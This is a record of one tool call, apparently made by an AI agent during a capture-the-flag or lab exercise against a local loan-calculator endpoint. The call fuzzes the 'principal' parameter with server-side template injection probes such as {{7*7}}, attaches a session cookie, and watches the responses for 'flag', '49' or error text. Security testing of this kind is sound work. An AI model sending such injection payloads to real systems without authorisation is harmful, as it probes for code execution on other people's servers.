# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":4,"fuzztag":true,"headers":{"Cookie":"session=eyJ1c2VyX2lkIjoxfQ.aw10zQ.n_0k-waIJORKlXSdcrERBOUhfY4; HttpOnly; Path=/"},"keyword":"flag|Internal Server|49|error","max-requests":6,"query":{"payment":"200","principal":"{{params::row(p1)}}","term":"{{int::row(36-36)}}"},"url":"http://127.0.0.1:32820/total_loan_payments","variables":{"p1":["{{7*7}}","abc","10000","test","{{7*'7'}}","{{1+1}}"]}},"identifier":"ssti_principal_row"}
```

